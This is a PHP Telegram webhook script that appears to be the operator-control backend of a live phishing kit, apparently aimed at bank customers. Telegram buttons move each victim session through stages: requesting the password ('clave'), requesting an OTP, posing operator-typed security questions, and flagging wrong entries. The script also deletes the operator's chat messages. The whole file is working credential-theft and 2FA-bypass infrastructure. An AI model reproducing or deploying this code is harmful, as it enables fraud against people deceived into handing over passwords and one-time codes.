<?php
require_once __DIR__ . '/config.php';

header('Content-Type: application/json; charset=utf-8');

$raw = @file_get_contents('php://input');
$update = json_decode((string)$raw, true);

if (!is_array($update)) {
    echo json_encode(['ok' => true]);
    exit;
}

$sesiones = cargarSesiones();

// 1) Botones en Telegram
if (isset($update['callback_query']) && is_array($update['callback_query'])) {
    $cq = $update['callback_query'];
    $cbId = (string)($cq['id'] ?? '');
    $data = (string)($cq['data'] ?? '');
    $msgIdActual = isset($cq['message']['message_id']) ? (int)$cq['message']['message_id'] : 0;
    $chatIdActual = isset($cq['message']['chat']['id']) ? (string)$cq['message']['chat']['id'] : CHAT_ID;

    $partes = explode('|', $data, 3);
    $prefijo = trim((string)($partes[0] ?? ''));
    $accion = trim((string)($partes[1] ?? ''));
    $sid = limpiarId((string)($partes[2] ?? ''));

    if ($prefijo !== 'act') {
        $accion = $prefijo;
        $sid = limpiarId((string)($partes[1] ?? ''));
    }

    // Responde al callback de inmediato para que Telegram no muestre reloj de espera
    responderCallbackTelegram($cbId, 'Acción enviada con éxito', false);

    if ($sid === '' || !isset($sesiones[$sid]) || !is_array($sesiones[$sid])) {
        echo json_encode(['ok' => true]);
        exit;
    }

    $s =& $sesiones[$sid];
    if ($msgIdActual > 0) {
        $s['message_id'] = $msgIdActual;
    }
    if ($chatIdActual !== '') {
        $s['chat_id'] = $chatIdActual;
    }

    switch ($accion) {
        case 'preguntas':
            $s['esperando_preguntas_paso'] = 1;
            $s['pregunta_1'] = '-';
            $s['pregunta_2'] = '-';
            $s['destino'] = 'carga';
            $s['error'] = false;
            $s['estado'] = '✍️ Esperando Pregunta 1';
            $s['ultimo_cambio'] = time();
            guardarSesiones($sesiones);
            actualizarTarjetaTelegram($sid, $s, false);
            enviarPromptPreguntaTelegram($sid, $s, 1);
            guardarSesiones($sesiones);
            break;

        case 'preguntas_err':
            $s['esperando_preguntas_paso'] = null;
            $s['destino'] = 'preguntas_err';
            $s['error'] = true;
            $s['estado'] = '⚠️ Preguntas erradas';
            $s['ultimo_cambio'] = time();
            guardarSesiones($sesiones);
            actualizarTarjetaTelegram($sid, $s, false);
            guardarSesiones($sesiones);
            break;

        case 'clave':
            $s['esperando_preguntas_paso'] = null;
            $s['destino'] = 'clave';
            $s['error'] = false;
            $s['estado'] = '🔑 Solicitando clave';
            $s['ultimo_cambio'] = time();
            guardarSesiones($sesiones);
            actualizarTarjetaTelegram($sid, $s, false);
            guardarSesiones($sesiones);
            break;

        case 'clave_err':
            $s['esperando_preguntas_paso'] = null;
            $s['destino'] = 'clave_err';
            $s['error'] = true;
            $s['estado'] = '❌ Clave errónea';
            $s['ultimo_cambio'] = time();
            guardarSesiones($sesiones);
            actualizarTarjetaTelegram($sid, $s, false);
            guardarSesiones($sesiones);
            break;

        case 'otp':
            $s['esperando_preguntas_paso'] = null;
            $s['destino'] = 'otp';
            $s['error'] = false;
            $s['estado'] = '📲 Solicitando OTP';
            $s['ultimo_cambio'] = time();
            guardarSesiones($sesiones);
            actualizarTarjetaTelegram($sid, $s, false);
            guardarSesiones($sesiones);
            break;

        case 'ok':
            $s['esperando_preguntas_paso'] = null;
            $s['destino'] = 'finalizado';
            $s['error'] = false;
            $s['estado'] = '✅ Finalizado / OK';
            $s['ultimo_cambio'] = time();
            guardarSesiones($sesiones);
            actualizarTarjetaTelegram($sid, $s, false);
            guardarSesiones($sesiones);
            break;

        default:
            break;
    }

    echo json_encode(['ok' => true]);
    exit;
}

// 2) Respuesta (Reply) del operador para Pregunta 1 y luego Pregunta 2
if (isset($update['message']) && is_array($update['message'])) {
    $msg = $update['message'];
    $texto = trim((string)($msg['text'] ?? ''));
    $msgUsuarioId = isset($msg['message_id']) ? (int)$msg['message_id'] : 0;
    $replyToId = isset($msg['reply_to_message']['message_id']) ? (int)$msg['reply_to_message']['message_id'] : 0;
    $chatIdMsg = isset($msg['chat']['id']) ? (string)$msg['chat']['id'] : CHAT_ID;

    if ($texto !== '' && $replyToId > 0) {
        foreach ($sesiones as $sidKey => &$sItem) {
            if (!is_array($sItem)) {
                continue;
            }

            $esMensajeSesion = ((int)($sItem['message_id'] ?? 0) === $replyToId);
            $esMensajePrompt = ((int)($sItem['prompt_msg_id'] ?? 0) === $replyToId);

            if ($esMensajeSesion || $esMensajePrompt) {
                $sItem['chat_id'] = $chatIdMsg;
                $pasoActual = (int)($sItem['esperando_preguntas_paso'] ?? 0);

                // Elimina el mensaje escrito por el operador y el prompt anterior para no dejar basura en el chat
                if ($msgUsuarioId > 0) {
                    borrarMensajeTelegram($chatIdMsg, $msgUsuarioId);
                }
                if (!empty($sItem['prompt_msg_id'])) {
                    borrarMensajeTelegram($chatIdMsg, (int)$sItem['prompt_msg_id']);
                    $sItem['prompt_msg_id'] = null;
                }

                if ($pasoActual === 2) {
                    $sItem['pregunta_2'] = $texto;
                    $sItem['esperando_preguntas_paso'] = null;
                    $sItem['destino'] = 'preguntas';
                    $sItem['error'] = false;
                    $sItem['estado'] = '❓ 2 preguntas enviadas';
                    $sItem['ultimo_cambio'] = time();
                    guardarSesiones($sesiones);
                    actualizarTarjetaTelegram($sidKey, $sItem, false);
                    guardarSesiones($sesiones);
                } else {
                    $sItem['pregunta_1'] = $texto;
                    $sItem['pregunta_2'] = '-';
                    $sItem['esperando_preguntas_paso'] = 2;
                    $sItem['destino'] = 'carga';
                    $sItem['error'] = false;
                    $sItem['estado'] = '✍️ Pregunta 1 lista — Esperando Pregunta 2';
                    $sItem['ultimo_cambio'] = time();
                    guardarSesiones($sesiones);
                    actualizarTarjetaTelegram($sidKey, $sItem, false);
                    enviarPromptPreguntaTelegram($sidKey, $sItem, 2);
                    guardarSesiones($sesiones);
                }

                break;
            }
        }
        unset($sItem);
    }
}

echo json_encode(['ok' => true]);
